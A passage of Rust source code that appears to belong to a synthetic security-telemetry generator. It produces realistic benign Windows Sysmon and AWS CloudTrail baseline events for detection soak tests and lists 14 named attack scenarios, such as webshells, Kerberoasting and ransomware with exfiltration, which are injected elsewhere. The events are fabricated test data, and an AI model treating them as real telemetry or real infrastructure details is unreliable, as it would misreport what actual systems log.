//! Realistic 20 TB/day Continuous Baselines & OOM Stress Helpers (`2.7.3`).
//!
//! Upgrades Windows Sysmon & AWS CloudTrail telemetry when `--realistic-baselines`
//! is enabled (keeping legacy `--seed` benchmark streams 100% byte-identical!)
//! and provides deterministic, real-world correlated attack needles for
//! `--inject-attacks` during 20 TB/day GCP soak tests.

use chrono::{DateTime, Duration, Utc};
use rand::Rng;

use crate::entity::Entity;
use crate::event::Event;
use crate::generators::aws_vpc_flow::{
    KAFKA_UAT_HOST, KAFKA_UAT_INSTANCE_ID, KAFKA_UAT_IP, KAFKA_UAT_ROLE_ARN,
};
use crate::generators::{
    stable_hash, ApacheGenerator, AwsS3AccessGenerator, AwsVpcFlowGenerator, AzureSigninGenerator,
    CloudflareGenerator, EnterpriseDnsGenerator, GithubAuditGenerator, KubernetesAuditGenerator,
    LinuxAuditdGenerator, LinuxSysmonGenerator, Microsoft365Generator, OktaGenerator,
    SysmonGenerator, WindowsEventGenerator,
};

/// Total number of correlated enterprise attack scenarios in [`generate_attack_needle`].
pub const ATTACK_SCENARIO_COUNT: usize = 14;

/// Canonical names of all 14 enterprise attack scenarios in rotation order (`0..14`).
pub const ATTACK_SCENARIO_NAMES: [&str; ATTACK_SCENARIO_COUNT] = [
    "web_edr_iis_webshell",
    "blind_post_ssrf_oast",
    "cloud_iam_recon_and_priv",
    "okta_mfa_fatigue_takeover",
    "linux_java_rce_and_internal_ncat",
    "server_weird_domain_egress",
    "kafka_unauth_rce_imds_cloud_k8s",
    "web_auth_bypass_cred_harvest_saas_pivot",
    "ai_pentest_zz_dns_and_rogue_host",
    "k8s_sa_token_theft_priv_escape",
    "ad_kerberoast_smb_lateral_domain_admin",
    "github_ci_supply_chain_and_pat",
    "endpoint_persistence_ransomware_and_s3_exfil",
    "common_apache_curl_hidden_url_to_tk",
];

/// Configuration for realistic enterprise baseline convergence + adversarial OOM stress.
#[derive(Debug, Clone, Copy)]
pub struct RealisticBaselineConfig {
    /// Fraction (`0.0..=0.85`) of events turned into adversarial cardinality/OOM stressors
    /// (spoofed random `Host:` headers, SPA-200 random URL floods, random failed-login
    /// usernames, unbounded ephemeral STS/K8s/CI churn, backdated 48h skew events).
    pub oom_stress_rate: f64,
}

impl Default for RealisticBaselineConfig {
    fn default() -> Self {
        Self {
            oom_stress_rate: 0.05,
        }
    }
}

fn is_server_entity(entity: &Entity) -> bool {
    entity.ip.starts_with("10.2.") || entity.hostname.starts_with("SRV-")
}

/// Realistic role-scoped Windows Sysmon (`windows_sysmon`) generator for 2.7.3 baselining:
/// - Habitual "ugly" enterprise process/CLI baselines: IIS (`w3wp.exe -> cmd.exe /c pdfgen.bat`),
///   Exchange HM (`MSExchangeHMWorker.exe -> cmd.exe -> nltest`), SCCM/Intune base64 PowerShell
///   compliance scripts (`CcmExec.exe -> powershell.exe -EncodedCommand ...`), Qualys/CrowdStrike
///   scheduled `wmic` / `reg query` / `netstat`, SQL Server `bcp.exe` jobs, massive Java classpaths
///   with volatile PID/tmp tokens, and weekly Patch Tuesday KBs (`KB5040xxx.msi`)
/// - Workstation vs. server DNS split (noisy real-world ad-tech/CDN/telemetry/SafeBrowsing DNS on
///   workstations vs. tight role-scoped upstream APIs + internal `*.corp.local` on servers)
/// - Zipfian habitual network targets with realistic `DestinationHostname="-"`
pub fn generate_realistic_sysmon(
    sysmon: &SysmonGenerator,
    ts: DateTime<Utc>,
    entity: &Entity,
    cfg: RealisticBaselineConfig,
    rng: &mut impl Rng,
) -> Event {
    let h = stable_hash(&entity.hostname);
    let server = is_server_entity(entity);
    // Occasional 48h backdated event-time skew probe under OOM stress (exercises `within_skew_bound`)
    let eff_ts = if rng.random::<f64>() < cfg.oom_stress_rate * 0.1 {
        ts - Duration::hours(48)
    } else {
        ts
    };
    let r: f64 = rng.random();
    if r < 0.50 {
        // Role-scoped EventID 1 ProcessCreate (converges cleanly per host!)
        let inv_id = rng.random_range(10_000u32..9_999_999);
        let kb_id = rng.random_range(5040000u32..5049999);
        let sess_hex = format!("{:08x}", rng.random::<u32>());
        let (user, p_img, img, cmd) = if server {
            match h % 4 {
                // IIS web servers (habitual legacy w3wp -> cmd pdfgen.bat + w3wp -> cvtres + Qualys)
                0 => match rng.random_range(0u8..5) {
                    0 => (
                        r"IIS APPPOOL\BillingApp".to_string(),
                        r"C:\Windows\System32\inetsrv\w3wp.exe",
                        r"C:\Windows\System32\cmd.exe",
                        format!(r"C:\Windows\System32\cmd.exe /c C:\apps\pdf\pdfgen.bat C:\tmp\inv_{inv_id}.html"),
                    ),
                    1 => (
                        r"IIS APPPOOL\BillingApp".to_string(),
                        r"C:\Windows\System32\inetsrv\w3wp.exe",
                        r"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\cvtres.exe",
                        format!(r"cvtres.exe /NOLOGO /READONLY /OUT:C:\Windows\Temp\{inv_id:08x}.res"),
                    ),
                    2 => (
                        r"NT AUTHORITY\SYSTEM".to_string(),
                        r"C:\Windows\servicing\TiWorker.exe",
                        r"C:\Windows\System32\msiexec.exe",
                        format!(r"C:\Windows\System32\msiexec.exe /i C:\Windows\SoftwareDistribution\Download\KB{kb_id}.msi /quiet /norestart"),
                    ),
                    3 => (
                        r"NT AUTHORITY\SYSTEM".to_string(),
                        r"C:\Program Files\Qualys\QualysAgent\QualysAgent.exe",
                        r"C:\Windows\System32\wbem\WMIC.exe",
                        r"wmic qfe list full /format:csv".to_string(),
                    ),
                    _ => (
                        r"NT AUTHORITY\SYSTEM".to_string(),
                        r"C:\Windows\System32\services.exe",
                        r"C:\Windows\System32\svchost.exe",
                        r"C:\Windows\System32\svchost.exe -k NetworkService -p".to_string(),
                    ),
                },
                // Exchange / Mail / DC servers (habitual MSExchangeHMWorker -> cmd -> nltest + Splunk PS)
                1 => match rng.random_range(0u8..4) {
                    0 => (
                        r"NT AUTHORITY\SYSTEM".to_string(),
                        r"C:\Program Files\Microsoft\Exchange Server\V15\Bin\MSExchangeHMWorker.exe",
                        r"C:\Windows\System32\cmd.exe",
                        r"cmd /c nltest /dclist:".to_string(),
                    ),
                    1 => (
                        r"NT AUTHORITY\SYSTEM".to_string(),
                        r"C:\Windows\System32\cmd.exe",
                        r"C:\Windows\System32\nltest.exe",
                        r"nltest /dclist:".to_string(),
                    ),
                    2 => (
                        r"NT AUTHORITY\SYSTEM".to_string(),
                        r"C:\Program Files\SplunkUniversalForwarder\bin\splunkd.exe",
                        r"C:\Program Files\SplunkUniversalForwarder\bin\splunk-powershell.exe",
                        r#""C:\Program Files\SplunkUniversalForwarder\bin\splunk-powershell.exe" --ps2"#.to_string(),
                    ),
                    _ => (
                        r"NT AUTHORITY\SYSTEM".to_string(),
                        r"C:\Program Files\Qualys\QualysAgent\QualysAgent.exe",
                        r"C:\Windows\System32\reg.exe",
                        r"reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall".to_string(),
                    ),
                },
                // SQL / ERP / Batch servers (habitual sqlservr -> cmd -> bcp + massive Java classpath!)
                2 => match rng.random_range(0u8..4) {
                    0 => (
                        r"NT SERVICE\MSSQLSERVER".to_string(),
                        r"C:\Program Files\Microsoft SQL Server\MSSQL16\MSSQL\Binn\sqlservr.exe",
                        r"C:\Windows\System32\cmd.exe",
                        format!(r"C:\Windows\System32\cmd.exe /c bcp.exe dbo.LedgerExport out C:\exports\ledger_{inv_id}.csv -T -c"),
                    ),
                    1 => (
                        r"NT AUTHORITY\NETWORK SERVICE".to_string(),
                        r"C:\Windows\System32\services.exe",
                        r"C:\Program Files\Java\jdk-21\bin\java.exe",
                        format!(r"java.exe -Xmx4g -Djava.io.tmpdir=C:\tmp\app_{inv_id} -cp C:\app\lib\core.jar;C:\app\lib\spring.jar;C:\app\lib\jackson.jar com.acme.BillingWorker --worker-id={inv_id} --session={sess_hex}"),
                    ),
                    2 => (
                        r"NT AUTHORITY\SYSTEM".to_string(),
                        r"C:\Program Files\CrowdStrike\CSFalconService.exe",
                        r"C:\Windows\System32\netstat.exe",
                        r"netstat.exe -ano".to_string(),
                    ),
                    _ => (
                        r"NT AUTHORITY\SYSTEM".to_string(),
                        r"C:\Windows\servicing\TiWorker.exe",
                        r"C:\Windows\System32\msiexec.exe",
                        format!(r"C:\Windows\System32\msiexec.exe /i C:\Windows\SoftwareDistribution\Download\KB{kb_id}.msi /quiet /norestart"),
                    ),
                },
                // App / CI / Monitoring servers
                _ => match rng.random_range(0u8..4) {
                    0 => (
                        r"NT AUTHORITY\SYSTEM".to_string(),
                        r"C:\Windows\CCM\CcmExec.exe",
                        r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                        r"powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass -EncodedCommand JABwAGEAdABoACAAPQAgACcAQwA6AFwAUAByAG8AZwByAGEAbQBEAGEAdABhACcA".to_string(),
                    ),
                    1 => (
                        r"NT AUTHORITY\SYSTEM".to_string(),
                        r"C:\Program Files\Qualys\QualysAgent\QualysAgent.exe",
                        r"C:\Windows\System32\wbem\WMIC.exe",
                        r"wmic qfe list full /format:csv".to_string(),
                    ),
                    2 => (
                        r"NT AUTHORITY\NETWORK SERVICE".to_string(),
                        r"C:\Windows\System32\services.exe",
                        r"C:\Program Files\Java\jdk-21\bin\java.exe",
                        format!(r"java.exe -Xmx4g -Djava.io.tmpdir=C:\tmp\app_{inv_id} -cp C:\app\lib\core.jar;C:\app\lib\spring.jar com.acme.ApiWorker --worker-id={inv_id}"),
                    ),
                    _ => (
                        r"NT AUTHORITY\SYSTEM".to_string(),
                        r"C:\Windows\System32\services.exe",
                        r"C:\Windows\System32\svchost.exe",
                        r"C:\Windows\System32\svchost.exe -k netsvcs -p".to_string(),
                    ),
                },
            }
        } else {
            // Workstations / Corporate laptops (Chrome, Office, SCCM/Intune base64 PS, EDR/Qualys!)
            match rng.random_range(0u8..6) {
                0 => (
                    format!("{}\\{}", entity.domain.to_uppercase(), entity.user.split('\\').next_back().unwrap_or(&entity.user)),
                    r"C:\Windows\explorer.exe",
                    r"C:\Program Files\Google\Chrome\Application\chrome.exe",
                    r#""C:\Program Files\Google\Chrome\Application\chrome.exe" --type=renderer"#.to_string(),
                ),
                1 => (
                    r"NT AUTHORITY\SYSTEM".to_string(),
                    r"C:\Windows\CCM\CcmExec.exe",
                    r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                    r"powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass -EncodedCommand JABwAGEAdABoACAAPQAgACcAQwA6AFwAUAByAG8AZwByAGEAbQBEAGEAdABhACcA".to_string(),
                ),
                2 => (
                    r"NT AUTHORITY\SYSTEM".to_string(),
                    r"C:\Program Files (x86)\Microsoft Intune Management Extension\Microsoft.Management.Services.IntuneWindowsAgent.exe",
                    r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                    r"powershell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File C:\ProgramData\Microsoft\IntuneManagementExtension\Policies\Scripts\compliance_check.ps1".to_string(),
                ),
                3 => (
                    r"NT AUTHORITY\SYSTEM".to_string(),
                    r"C:\Program Files\CrowdStrike\CSFalconService.exe",
                    r"C:\Windows\System32\netstat.exe",
                    r"netstat.exe -ano".to_string(),
                ),
                4 => (
                    r"NT AUTHORITY\SYSTEM".to_string(),
                    r"C:\Windows\System32\SearchIndexer.exe",
                    r"C:\Windows\System32\SearchProtocolHost.exe",
                    r"C:\Windows\System32\SearchProtocolHost.exe Global\UsGthrFltPipeMssGthrPipe6_".to_string(),
                ),
                _ => (
                    r"NT AUTHORITY\SYSTEM".to_string(),
                    r"C:\Windows\System32\services.exe",
                    r"C:\Windows\System32\svchost.exe",
                    r"C:\Windows\System32\svchost.exe -k netsvcs -p".to_string(),
                ),
            }
        };
        let event_data = serde_json::json!({
            "RuleName": "ProcessCreate",
            "UtcTime": eff_ts.format("%Y-%m-%d %H:%M:%S.%3f").to_string(),
            "ProcessGuid": format!("{{{}}}", crate::rng::uuid()),
            "ProcessId": rng.random_range(1200u32..40000).to_string(),
            "Image": img,
            "OriginalFileName": img.rsplit('\\').next().unwrap_or(img),
            "CommandLine": cmd,
            "CurrentDirectory": r"C:\Windows\system32\",
            "User": user,
            "IntegrityLevel": "Medium",
            "Hashes": "SHA256=e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
            "ParentProcessGuid": format!("{{{}}}", crate::rng::uuid()),
            "ParentProcessId": rng.random_range(300u32..1199).to_string(),
            "ParentImage": p_img,
            "ParentCommandLine": p_img,
            "ParentUser": user,
        });
        let msg = serde_json::json!({
            "channel": "Microsoft-Windows-Sysmon/Operational",
            "computer": entity.fqdn(),
            "event_data": event_data,
            "event_id": 1,
            "host": entity.fqdn(),
            "level": "Information",
            "message": "Process Create",
            "provider_name": "Microsoft-Windows-Sysmon",
            "record_id": rng.random_range(10000u32..9999999),
            "timestamp": eff_ts.format("%Y-%m-%dT%H:%M:%S%.6fZ").to_string(),
        });
        Event {
            message: serde_json::to_string(&msg).unwrap(),
            timestamp: eff_ts.format("%Y-%m-%dT%H:%M:%S%.3fZ").to_string(),
            source_type: "windows_sysmon".to_string(),
            display_label: format!("[sysmon:1] {}", entity.hostname),
        }
    } else if r < 0.78 {
        // EventID 22: Workstation vs. Server DNS split!
        // Servers resolve a tight habitual set of upstream APIs + internal `*.corp.local` + OS updates;
        // Workstations resolve messy real-world ad-tech, CDN shards, SafeBrowsing, telemetry & OCSP!
        let (proc_img, qname) = if server {
            match (h + rng.random_range(0..5)) % 6 {
                0 => (
                    r"C:\Windows\System32\inetsrv\w3wp.exe",
                    "api.stripe.com".to_string(),
                ),
                1 => (
                    r"C:\Windows\System32\svchost.exe",
                    "download.windowsupdate.com".to_string(),
                ),
                2 => (
                    r"C:\Program Files\Datadog\Datadog Agent\bin\agent.exe",
                    "http-intake.logs.datadoghq.com".to_string(),
                ),
                3 => (
                    r"C:\Windows\System32\svchost.exe",
                    "dc01.corp.local".to_string(),
                ),
                4 => (
                    r"C:\Windows\System32\svchost.exe",
                    "s3.us-east-1.amazonaws.com".to_string(),
                ),
                _ => (
                    r"C:\Windows\System32\svchost.exe",
                    "login.microsoftonline.com".to_string(),
                ),
            }
        } else {
            match rng.random_range(0u8..10) {
                0 => (
                    r"C:\Windows\SystemApps\MicrosoftWindows.Client.CBS\SearchHost.exe",
                    format!("{:016x}{:016x}.azr.footprintdns.com", rng.random::<u64>(), rng.random::<u64>()),
                ),
                1 => (
                    r"C:\Program Files\Google\Chrome\Application\chrome.exe",
                    format!("edge-{:08x}.d.akamaiedge.net", rng.random::<u32>()),
                ),
                2 => (
                    r"C:\Program Files\Google\Chrome\Application\chrome.exe",
                    format!("d{:08x}.cloudfront.net", rng.random::<u32>()),
                ),
                3 => (
                    r"C:\Program Files\Google\Chrome\Application\chrome.exe",
                    "pixel-us-east.doubleclick.net".to_string(),
                ),
                4 => (
                    r"C:\Program Files\Google\Chrome\Application\chrome.exe",
                    format!("trk-{}.sendgrid.net", rng.random_range(1000u32..9999)),
                ),
                5 => (
                    r"C:\Program Files\Google\Chrome\Application\chrome.exe",
                    "safebrowsing.googleapis.com".to_string(),
                ),
                6 => (
                    r"C:\Windows\System32\svchost.exe",
                    "v10.events.data.microsoft.com".to_string(),
                ),
                7 => (
                    r"C:\Windows\System32\svchost.exe",
                    "wpad.corp.local".to_string(),
                ),
                8 => (
                    r"C:\Program Files\Google\Chrome\Application\chrome.exe",
                    "login.microsoftonline.com".to_string(),
                ),
                _ => (
                    r"C:\Program Files\Google\Chrome\Application\chrome.exe",
                    format!("b{:06x}.s3-accelerate.amazonaws.com", rng.random::<u32>() & 0xffffff),
                ),
            }
        };
        let event_data = serde_json::json!({
            "RuleName": "-",
            "UtcTime": eff_ts.format("%Y-%m-%d %H:%M:%S.%3f").to_string(),
            "ProcessGuid": format!("{{{}}}", crate::rng::uuid()),
            "ProcessId": rng.random_range(1000u32..30000).to_string(),
            "QueryName": qname,
            "QueryStatus": "0",
            "QueryResults": "type:  1 52.96.165.130;",
            "Image": proc_img,
            "User": r"NT AUTHORITY\SYSTEM",
        });
        let msg = serde_json::json!({
            "channel": "Microsoft-Windows-Sysmon/Operational",
            "computer": entity.fqdn(),
            "event_data": event_data,
            "event_id": 22,
            "host": entity.fqdn(),
            "level": "Information",
            "message": "Dns query",
            "provider_name": "Microsoft-Windows-Sysmon",
            "record_id": rng.random_range(10000u32..9999999),
            "timestamp": eff_ts.format("%Y-%m-%dT%H:%M:%S%.6fZ").to_string(),
        });
        Event {
            message: serde_json::to_string(&msg).unwrap(),
            timestamp: eff_ts.format("%Y-%m-%dT%H:%M:%S%.3fZ").to_string(),
            source_type: "windows_sysmon".to_string(),
            display_label: format!("[sysmon:22] {}", entity.hostname),
        }
    } else if r < 0.88 {
        // EventID 3: Zipfian habitual internal/external network targets (with realistic `DestinationHostname: "-"`)
        let (dst_ip, dst_port) = match (h + rng.random_range(0..4)) % 6 {
            0 => ("10.10.1.10", 389u16),  // AD DC LDAP
            1 => ("10.10.1.10", 88u16),   // AD Kerberos
            2 => ("10.10.20.5", 1433u16), // SQL Server
            3 => ("52.96.165.130", 443u16),
            4 => ("142.250.190.46", 443u16),
            _ => ("10.10.5.20", 443u16),
        };
        let event_data = serde_json::json!({
            "RuleName": "NetworkConnect",
            "UtcTime": eff_ts.format("%Y-%m-%d %H:%M:%S.%3f").to_string(),
            "ProcessGuid": format!("{{{}}}", crate::rng::uuid()),
            "ProcessId": rng.random_range(1000u32..30000).to_string(),
            "Image": r"C:\Windows\System32\svchost.exe",
            "User": r"NT AUTHORITY\SYSTEM",
            "Protocol": "tcp",
            "Initiated": "true",
            "SourceIp": entity.ip,
            "SourcePort": rng.random_range(49152u16..65535).to_string(),
            "DestinationIp": dst_ip,
            "DestinationHostname": "-",
            "DestinationPort": dst_port.to_string(),
        });
        let msg = serde_json::json!({
            "channel": "Microsoft-Windows-Sysmon/Operational",
            "computer": entity.fqdn(),
            "event_data": event_data,
            "event_id": 3,
            "host": entity.fqdn(),
            "level": "Information",
            "message": "Network connection detected",
            "provider_name": "Microsoft-Windows-Sysmon",
            "record_id": rng.random_range(10000u32..9999999),
            "timestamp": eff_ts.format("%Y-%m-%dT%H:%M:%S%.6fZ").to_string(),
        });
        Event {
            message: serde_json::to_string(&msg).unwrap(),
            timestamp: eff_ts.format("%Y-%m-%dT%H:%M:%S%.3fZ").to_string(),
            source_type: "windows_sysmon".to_string(),
            display_label: format!("[sysmon:3] {} -> {dst_ip}:{dst_port}", entity.hostname),
        }
    } else if r < 0.93 {
        // EventID 11: Routine low-volume FileCreate (`class_uid = 1001`) baseline
        let short_user = entity.user.split('\\').next_back().unwrap_or("user");
        let (img, target_file) = match rng.random_range(0u8..3) {
            0 => (
                r"C:\Program Files\Google\Chrome\Application\chrome.exe",
                format!(r"C:\Users\{short_user}\AppData\Local\Google\Chrome\User Data\Default\Cache\f_{:06x}", rng.random::<u32>() & 0xffffff),
            ),
            1 => (
                r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE",
                format!(r"C:\Users\{short_user}\AppData\Local\Temp\~WRL{:04}.tmp", rng.random_range(1000u16..9999)),
            ),
            _ => (
                r"C:\Windows\System32\svchost.exe",
                format!(r"C:\Windows\Temp\diag_{:04}.log", rng.random_range(1000u16..9999)),
            ),
        };
        let event_data = serde_json::json!({
            "RuleName": "FileCreate",
            "UtcTime": eff_ts.format("%Y-%m-%d %H:%M:%S.%3f").to_string(),
            "ProcessGuid": format!("{{{}}}", crate::rng::uuid()),
            "ProcessId": rng.random_range(1200u32..30000).to_string(),
            "Image": img,
            "TargetFilename": target_file,
            "CreationUtcTime": eff_ts.format("%Y-%m-%d %H:%M:%S.%3f").to_string(),
            "User": format!("{}\\{}", entity.domain.to_uppercase(), short_user),
        });
        let msg = serde_json::json!({
            "channel": "Microsoft-Windows-Sysmon/Operational",
            "computer": entity.fqdn(),
            "event_data": event_data,
            "event_id": 11,
            "host": entity.fqdn(),
            "level": "Information",
            "message": "File created",
            "provider_name": "Microsoft-Windows-Sysmon",
            "record_id": rng.random_range(10000u32..9999999),
            "timestamp": eff_ts.format("%Y-%m-%dT%H:%M:%S%.6fZ").to_string(),
        });
        Event {
            message: serde_json::to_string(&msg).unwrap(),
            timestamp: eff_ts.format("%Y-%m-%dT%H:%M:%S%.3fZ").to_string(),
            source_type: "windows_sysmon".to_string(),
            display_label: format!("[sysmon:11] {}", entity.hostname),
        }
    } else if r < 0.97 {
        // EventID 12 / 13: Routine low-volume Windows Registry (`201001` / `201002`) baseline
        let is_key = rng.random_bool(0.5);
        let (eid, event_data, desc) = if is_key {
            (
                12u16,
                serde_json::json!({
                    "RuleName": "RegistryEvent",
                    "EventType": "CreateKey",
                    "UtcTime": eff_ts.format("%Y-%m-%d %H:%M:%S.%3f").to_string(),
                    "ProcessGuid": format!("{{{}}}", crate::rng::uuid()),
                    "ProcessId": rng.random_range(1200u32..30000).to_string(),
                    "Image": r"C:\Windows\System32\svchost.exe",
                    "TargetObject": r"HKLM\SOFTWARE\Microsoft\Windows Defender\Scan\History",
                    "User": r"NT AUTHORITY\SYSTEM",
                }),
                "Registry object added or deleted",
            )
        } else {
            (
                13u16,
                serde_json::json!({
                    "RuleName": "RegistryEvent",
                    "EventType": "SetValue",
                    "UtcTime": eff_ts.format("%Y-%m-%d %H:%M:%S.%3f").to_string(),
                    "ProcessGuid": format!("{{{}}}", crate::rng::uuid()),
                    "ProcessId": rng.random_range(1200u32..30000).to_string(),
                    "Image": r"C:\Windows\System32\svchost.exe",
                    "TargetObject": r"HKLM\SOFTWARE\Microsoft\Windows Defender\Scan\LastQuickScanTime",
                    "Details": eff_ts.format("%Y-%m-%dT%H:%M:%SZ").to_string(),
                    "User": r"NT AUTHORITY\SYSTEM",
                }),
                "Registry value set",
            )
        };
        let msg = serde_json::json!({
            "channel": "Microsoft-Windows-Sysmon/Operational",
            "computer": entity.fqdn(),
            "event_data": event_data,
            "event_id": eid,
            "host": entity.fqdn(),
            "level": "Information",
            "message": desc,
            "provider_name": "Microsoft-Windows-Sysmon",
            "record_id": rng.random_range(10000u32..9999999),
            "timestamp": eff_ts.format("%Y-%m-%dT%H:%M:%S%.6fZ").to_string(),
        });
        Event {
            message: serde_json::to_string(&msg).unwrap(),
            timestamp: eff_ts.format("%Y-%m-%dT%H:%M:%S%.3fZ").to_string(),
            source_type: "windows_sysmon".to_string(),
            display_label: format!("[sysmon:{eid}] {}", entity.hostname),
        }
    } else {
        // Remaining 3%: standard Ludus profile Sysmon events (ImageLoad / Registry / FileCreate)
        sysmon.generate(eff_ts, entity, rng)
    }
}

/// Realistic high-cardinality AWS CloudTrail generator (`aws_cloudtrail`) for 2.7.3 baselining:
/// - Ephemeral STS AssumedRole ARNs (`botocore-session-*`, `i-*`, `eks-node-*`, `github-runner-*`,
///   `pod-*`, human SSO emails) testing `canonical_subject` folding at 20 TB/day!
/// - Routine `ssm:GetParameter` (`withDecryption: false`) vs rare privileged writes
/// - Backdated event-time skew probes under `oom_stress_rate`
pub fn generate_realistic_cloudtrail(
    ts: DateTime<Utc>,
    entity: &Entity,
    cfg: RealisticBaselineConfig,
    rng: &mut impl Rng,
) -> Event {
    let eff_ts = if rng.random::<f64>() < cfg.oom_stress_rate * 0.1 {
        ts - Duration::hours(48)
    } else {
        ts
    };
    let h = stable_hash(&entity.hostname);
    let acct = "811596193553";
    let mut region = match h % 3 {
        0 => "us-east-1",
        1 => "us-west-2",
        _ => "eu-west-1",
    };

    // Dedicated baseline for `kafka-uat-ec2-role`: calls ONLY `s3:PutObject` and
    // `cloudwatch:PutMetricData` from `kafka-uat-01`'s IP (`10.2.50.10`) in `us-east-1`!
    let (arn, id_type, src_ip, svc, op, req_params, session_issuer_role, session_name) =
        match rng.random_range(0u8..7) {
            // Ephemeral EC2 instance STS session (`i-<17hex>`) -> must fold to `eks-prod-node`!
            0 => (
                format!(
                    "arn:aws:sts::{acct}:assumed-role/eks-prod-node/i-{:016x}",
                    rng.random::<u64>()
                ),
                "AssumedRole",
                "10.0.1.15",
                "ssm.amazonaws.com",
                "GetParameter",
                serde_json::json!({ "name": "/app/prod/feature_flags", "withDecryption": false }),
                None,
                None,
            ),
            // Ephemeral botocore SDK session -> must fold to `deploy-pipeline`!
            1 => (
                format!(
                    "arn:aws:sts::{acct}:assumed-role/deploy-pipeline/botocore-session-{}",
                    eff_ts.timestamp()
                ),
                "AssumedRole",
                "10.0.2.20",
                "s3.amazonaws.com",
                "GetObject",
                serde_json::json!({ "bucketName": "acme-artifacts", "key": format!("rel-{}.tar.gz", rng.random_range(100u32..99999)) }),
                None,
                None,
            ),
            // Ephemeral K8s pod IRSA session -> must fold to `payments-workload`!
            2 => (
                format!(
                    "arn:aws:sts::{acct}:assumed-role/payments-workload/payments-api-{:08x}b2-{:05x}",
                    rng.random::<u32>(),
                    rng.random::<u32>() & 0xfffff
                ),
                "AssumedRole",
                "10.0.3.42",
                "kms.amazonaws.com",
                "Decrypt",
                serde_json::json!({ "keyId": "alias/payments-data" }),
                None,
                None,
            ),
            // Ephemeral CI runner session -> must fold to `ci-release-role`!
            3 => (
                format!(
                    "arn:aws:sts::{acct}:assumed-role/ci-release-role/github-runner-linux-{}",
                    rng.random_range(1000u32..999999)
                ),
                "AssumedRole",
                "10.0.4.12",
                "ecr.amazonaws.com",
                "GetAuthorizationToken",
                serde_json::json!({}),
                None,
                None,
            ),
            // Stable named human SSO actor session -> preserves human actor email!
            4 => {
                let uname = entity
                    .user
                    .split('\\')
                    .next_back()
                    .unwrap_or("alice")
                    .to_ascii_lowercase();
                (
                    format!(
                        "arn:aws:sts::{acct}:assumed-role/AWSReservedSSO_ReadOnly/{uname}@corp.example"
                    ),
                    "AssumedRole",
                    "73.162.10.22",
                    "ec2.amazonaws.com",
                    "DescribeInstances",
                    serde_json::json!({}),
                    None,
                    None,
                )
            }
            // Dedicated `kafka-uat-ec2-role` baseline: strictly `s3:PutObject` or `cloudwatch:PutMetricData`
            // from `kafka-uat-01` (`10.2.50.10`) in `us-east-1`!
            5 => {
                region = "us-east-1";
                if rng.random_bool(0.5) {
                    (
                        KAFKA_UAT_ROLE_ARN.to_string(),
                        "AssumedRole",
                        KAFKA_UAT_IP,
                        "s3.amazonaws.com",
                        "PutObject",
                        serde_json::json!({ "bucketName": "acme-kafka-uat-snapshots", "key": format!("offsets/part-{}.bin", rng.random_range(0u32..64)) }),
                        Some("kafka-uat-ec2-role"),
                        Some(KAFKA_UAT_INSTANCE_ID),
                    )
                } else {
                    (
                        KAFKA_UAT_ROLE_ARN.to_string(),
                        "AssumedRole",
                        KAFKA_UAT_IP,
                        "monitoring.amazonaws.com",
                        "PutMetricData",
                        serde_json::json!({ "namespace": "Kafka/UAT", "metricName": "MessagesInPerSec" }),
                        Some("kafka-uat-ec2-role"),
                        Some(KAFKA_UAT_INSTANCE_ID),
                    )
                }
            }
            // Routine monitoring role
            _ => (
                format!("arn:aws:sts::{acct}:assumed-role/SecurityMonkey/secmonkey"),
                "AssumedRole",
                "10.0.5.9",
                "iam.amazonaws.com",
                "ListRoles",
                serde_json::json!({}),
                None,
                None,
            ),
        };

    let mut user_identity = serde_json::json!({
        "type": id_type,
        "principalId": format!(
            "AROA{:016X}:{}",
            rng.random::<u64>(),
            session_name.unwrap_or("session")
        ),
        "arn": arn,
        "accountId": acct,
    });
    if let Some(role_name) = session_issuer_role {
        user_identity["sessionContext"] = serde_json::json!({
            "sessionIssuer": {
                "type": "Role",
                "principalId": "AROA3Z2KAFKA000001",
                "arn": format!("arn:aws:iam::{acct}:role/{role_name}"),
                "accountId": acct,
                "userName": role_name,
            },
            "attributes": {
                "creationDate": eff_ts.format("%Y-%m-%dT%H:%M:%SZ").to_string(),
                "mfaAuthenticated": "false",
            }
        });
    }

    let payload = serde_json::json!({
        "eventVersion": "1.08",
        "userIdentity": user_identity,
        "eventTime": eff_ts.format("%Y-%m-%dT%H:%M:%SZ").to_string(),
        "eventSource": svc,
        "eventName": op,
        "awsRegion": region,
        "sourceIPAddress": src_ip,
        "userAgent": "aws-sdk-go/1.50.0",
        "requestParameters": req_params,
        "responseElements": null,
        "requestID": format!("{}", crate::rng::uuid()),
        "eventID": format!("{}", crate::rng::uuid()),
        "eventType": "AwsApiCall",
        "recipientAccountId": acct,
    });

    Event {
        message: serde_json::to_string(&payload).unwrap(),
        timestamp: eff_ts.format("%Y-%m-%dT%H:%M:%S%.3fZ").to_string(),
        source_type: "aws_cloudtrail".to_string(),
        display_label: format!("[cloudtrail:real] {op}"),
    }
}

/// Realistic corporate Windows Security Event generator (`windows_event`) for 2.7.3 baselining:
/// - Routine Kerberos TGS tickets (`EventID 4769`, AES256 `0x12`, 1–2 habitual SPNs per workstation,
///   including `ws-fin-010.corp.local` so Scenario 10's 16-SPN RC4 `0x17` Kerberoast pops cleanly!)
/// - Standard AD logons (`4624`/`4625`/`4634`), special privileges (`4672` -> OCSF `3003`),
///   and process launches (`4688`) across `WS-<DEPT>-###` / `LT-<DEPT>-###` / `SRV-<ROLE>##` hosts.
pub fn generate_realistic_winevt(
    winevt: &WindowsEventGenerator,
    ts: DateTime<Utc>,
    entity: &Entity,
    all_entities: &[Entity],
    cfg: RealisticBaselineConfig,
    rng: &mut impl Rng,
) -> Event {
    let eff_ts = if rng.random::<f64>() < cfg.oom_stress_rate * 0.05 {
        ts - Duration::hours(48)
    } else {
        ts
    };
    // 30% routine Kerberos TGS (4769, AES256 `0x12`, 1-2 habitual SPNs per workstation)
    if rng.random_bool(0.30) {
        const NORMAL_SPNS: &[&str] = &[
            "HTTP/intranet.corp.local",
            "cifs/SRV-FILE01.corp.local",
